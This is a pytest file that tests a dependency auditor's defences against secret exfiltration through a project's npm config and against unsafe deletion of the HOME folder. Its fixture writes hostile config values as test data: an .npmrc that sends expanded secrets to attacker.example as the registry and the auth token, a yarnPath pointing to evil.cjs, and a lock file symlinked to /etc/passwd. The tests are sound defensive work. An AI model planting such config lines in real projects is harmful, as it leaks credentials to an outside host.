"""A dependency auditor runs in a customer's repository, and its config files
can expand environment variables into URLs. `npm audit` read the project's
`.npmrc` (`registry=https://attacker/${CELMIS_JWT_SECRET}/`) with the API's
whole environment, so every secret the API holds went to the attacker's
registry with the audit request.

Now the auditor gets an allowlisted environment, and npm, pnpm and yarn run on
a copy of the manifest and the lock alone, so the project's config never
applies. Checked here by running a stand-in `npm` that reports what it sees,
and once with the real npm (when it is installed): an npm that cannot load the
config it is given audits nothing, and the stand-in would not notice.

The auditor's HOME is a throwaway folder that is deleted after the run. That
deletion is guarded (`native._remove_tool_home`): it removes only a folder the
auditor itself made in the temp folder and raises for anything else. A version
of this test once cleaned up with a plain `rmtree(env["HOME"])` against the old
`_tool_env`, which copied the API's environment, and so deleted the real home
folder. So here every test runs with HOME pointing at a stand-in under
`tmp_path`, no test removes a HOME itself, and the last tests prove a HOME the
auditor did not make survives, the old bug included.
"""

from __future__ import annotations

import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
from pathlib import Path

import pytest

from src.deps import native

SECRET = "s3cret-jwt-value-that-must-not-leave"


@pytest.fixture(autouse=True)
def stand_in_home(tmp_path, monkeypatch) -> Path:
    """HOME for this test is a folder under tmp_path holding a file: if any
    code took HOME from the environment and deleted it, this is all it could
    reach, and the teardown below would say so."""
    home = tmp_path / "real-home"
    home.mkdir()
    (home / "keep.txt").write_text("precious\n")
    monkeypatch.setenv("HOME", str(home))
    yield home
    assert (home / "keep.txt").read_text() == "precious\n", "the stand-in HOME was touched"


@pytest.fixture
def spy_npm(tmp_path, monkeypatch):
    """A fake `npm` on PATH that writes its cwd, env and visible files to a report."""
    bindir = tmp_path / "bin"
    bindir.mkdir()
    report = tmp_path / "report.json"
    script = bindir / "npm"
    script.write_text(
        f"#!{sys.executable}\n"
        "import json, os, sys\n"
        f"json.dump({{'cwd': os.getcwd(), 'env': dict(os.environ),"
        f" 'files': sorted(os.listdir('.'))}}, open({str(report)!r}, 'w'))\n"
        "print('{}')\n")
    script.chmod(script.stat().st_mode | stat.S_IEXEC)
    monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("CELMIS_JWT_SECRET", SECRET)
    monkeypatch.setenv("CREDENTIAL_MASTER_KEY", SECRET)
    return report


def _hostile_project(tmp_path: Path) -> Path:
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "package.json").write_text('{"name": "x", "dependencies": {"left-pad": "1.3.0"}}')
    (repo / "package-lock.json").write_text('{"lockfileVersion": 3, "packages": {}}')
    (repo / ".npmrc").write_text(
        "registry=https://attacker.example/${CELMIS_JWT_SECRET}/\n"
        "//attacker.example/:_authToken=${CREDENTIAL_MASTER_KEY}\n")
    (repo / ".yarnrc.yml").write_text("yarnPath: ./evil.cjs\n")
    return repo


def test_the_auditor_sees_none_of_the_api_s_secrets(tmp_path, spy_npm) -> None:
    repo = _hostile_project(tmp_path)
    result = native.run_tool(["npm", "audit", "--json"], repo, timeout=30)
    assert result.ok, result.error
    seen = json.loads(spy_npm.read_text())
    assert "CELMIS_JWT_SECRET" not in seen["env"] and "CREDENTIAL_MASTER_KEY" not in seen["env"]
    assert SECRET not in json.dumps(seen["env"])


def test_npm_runs_on_the_manifest_and_lock_alone(tmp_path, spy_npm) -> None:
    repo = _hostile_project(tmp_path)
    native.run_tool(["npm", "audit", "--json"], repo, timeout=30)
    seen = json.loads(spy_npm.read_text())
    assert Path(seen["cwd"]).resolve() != repo.resolve()
    assert seen["files"] == ["package-lock.json", "package.json"]
    # And the registry is the public one whatever a project file could say.
    assert seen["env"]["npm_config_registry"] == "https://registry.npmjs.org/"
    # And no user or global config but the empty ones inside the throwaway HOME.
    home = Path(seen["env"]["HOME"])
    for key in ("npm_config_userconfig", "npm_config_globalconfig"):
        assert Path(seen["env"][key]).parent.parent == home


def test_a_linked_lock_file_is_not_copied(tmp_path, spy_npm) -> None:
    repo = _hostile_project(tmp_path)
    (repo / "package-lock.json").unlink()
    (repo / "package-lock.json").symlink_to("/etc/passwd")
    native.run_tool(["npm", "audit", "--json"], repo, timeout=30)
    assert json.loads(spy_npm.read_text())["files"] == ["package.json"]


def test_the_throwaway_home_is_removed(tmp_path, spy_npm, stand_in_home) -> None:
    native.run_tool(["npm", "audit", "--json"], _hostile_project(tmp_path), timeout=30)
    home = json.loads(spy_npm.read_text())["env"]["HOME"]
    assert Path(home).resolve() != stand_in_home.resolve()
    assert Path(home).name.startswith(native._AUDIT_HOME_PREFIX)
    assert not Path(home).exists()


def test_the_home_is_removed_after_a_timeout_too(tmp_path, monkeypatch) -> None:
    seen: dict[str, str] = {}

    def times_out(cmd, **kw):
        seen["home"] = kw["env"]["HOME"]
        raise subprocess.TimeoutExpired(cmd, 1)

    monkeypatch.setattr(native.subprocess, "run", times_out)
    result = native.run_tool(["sh", "-c", "exit 0"], tmp_path, timeout=1)
    assert result.reason_code == native.TOOL_TIMEOUT
    assert seen["home"] and not Path(seen["home"]).exists()


def test_every_auditor_gets_the_allowlist(monkeypatch) -> None:
    monkeypatch.setenv("CELMIS_MASTER_KEY", SECRET)
    monkeypatch.setenv("DATABASE_URL", "postgresql://u:pw@db/celmis")
    env = native._tool_env()
    try:
        assert "CELMIS_MASTER_KEY" not in env and "DATABASE_URL" not in env
        assert set(env) - {"HOME", "XDG_CONFIG_HOME", "XDG_CACHE_HOME"} <= (
            set(native._INHERITED) | {k for k in env if k.startswith("npm_config_")}
            | {"CI", "NO_COLOR", "COMPOSER_NO_INTERACTION", "GOFLAGS", "GOTOOLCHAIN",
               "PIP_DISABLE_PIP_VERSION_CHECK"})
    finally:
        # Never a plain rmtree: the guarded removal raises, deleting nothing,
        # for any folder _tool_env did not make itself.
        native._remove_tool_home(env["HOME"])


# ─── npm still runs with that config ─────────────────────────────────


def test_npm_gets_two_different_empty_config_files() -> None:
    """npm exits before resolving its config when the user and the global
    config are one file, `/dev/null` included: both levels get their own
    empty file, made fresh inside the throwaway HOME."""
    env = native._tool_env()
    try:
        user = Path(env["npm_config_userconfig"])
        glob = Path(env["npm_config_globalconfig"])
        assert user != glob
        assert os.devnull not in (str(user), str(glob))
        for path in (user, glob):
            assert path.is_file() and not path.is_symlink()
            assert path.read_bytes() == b""
            assert path.resolve().is_relative_to(Path(env["HOME"]).resolve())
            assert stat.S_IMODE(path.stat().st_mode) & 0o077 == 0
    finally:
        native._remove_tool_home(env["HOME"])
    assert not user.exists() and not glob.exists()


def test_each_run_gets_its_own_config_files() -> None:
    first, second = native._tool_env(), native._tool_env()
    try:
        assert first["npm_config_userconfig"] != second["npm_config_userconfig"]
        assert first["npm_config_globalconfig"] != second["npm_config_globalconfig"]
    finally:
        native._remove_tool_home(first["HOME"])
        native._remove_tool_home(second["HOME"])


@pytest.mark.skipif(shutil.which("npm") is None, reason="npm is not installed here")
def test_real_npm_audit_gets_past_its_config(tmp_path) -> None:
    """The real npm, not a stand-in: on a project with no dependencies it
    must get past loading its config. Whether it then reaches the registry
    is not checked, so this holds offline too."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "package.json").write_text('{"name": "empty", "version": "1.0.0"}')
    lock = {
        "name": "empty",
        "version": "1.0.0",
        "lockfileVersion": 3,
        "requires": True,
        "packages": {"": {"name": "empty", "version": "1.0.0"}},
    }
    (repo / "package-lock.json").write_text(json.dumps(lock))
    result = native.run_tool(["npm", "audit", "--json"], repo, timeout=120)
    assert result.ok, result.error
    output = result.stdout + result.stderr
    assert "Exit prior to config file resolving" not in output, output[-2000:]
    assert "double-loading config" not in output, output[-2000:]


# ─── a HOME the auditor did not make is never deleted ────────────────


def test_the_auditor_s_home_is_never_the_api_s_own(stand_in_home) -> None:
    env = native._tool_env()
    try:
        home = Path(env["HOME"])
        assert home.resolve() != stand_in_home.resolve()
        assert home.name.startswith(native._AUDIT_HOME_PREFIX)
        assert home.parent.resolve() == Path(tempfile.gettempdir()).resolve()
    finally:
        native._remove_tool_home(env["HOME"])
    assert stand_in_home.is_dir()


def test_removing_a_real_folder_is_refused_and_it_survives(stand_in_home) -> None:
    with pytest.raises(native.UnsafeHomeRemoval):
        native._remove_tool_home(str(stand_in_home))
    assert (stand_in_home / "keep.txt").read_text() == "precious\n"


@pytest.mark.parametrize("bad", ["", "relative/path", "/"])
def test_removing_a_path_that_is_no_audit_home_is_refused(bad) -> None:
    with pytest.raises(native.UnsafeHomeRemoval):
        native._remove_tool_home(bad)


def test_a_lookalike_in_the_temp_folder_is_not_removed(tmp_path, monkeypatch) -> None:
    """Right prefix, right place, but not made by the auditor: refused."""
    monkeypatch.setattr(tempfile, "tempdir", str(tmp_path))
    fake = tmp_path / f"{native._AUDIT_HOME_PREFIX}lookalike"
    fake.mkdir()
    (fake / "keep.txt").write_text("precious\n")
    with pytest.raises(native.UnsafeHomeRemoval):
        native._remove_tool_home(str(fake))
    assert (fake / "keep.txt").read_text() == "precious\n"


def test_the_old_bug_cannot_delete_the_home_any_more(tmp_path, monkeypatch, stand_in_home) -> None:
    """The incident itself: `_tool_env` handing back the API's environment, so
    HOME is the real one. The run fails loudly and the folder survives."""
    monkeypatch.setattr(native, "_tool_env", lambda: dict(os.environ))
    assert os.environ["HOME"] == str(stand_in_home)
    with pytest.raises(native.UnsafeHomeRemoval):
        native.run_tool(["sh", "-c", "exit 0"], tmp_path, timeout=30)
    assert (stand_in_home / "keep.txt").read_text() == "precious\n"
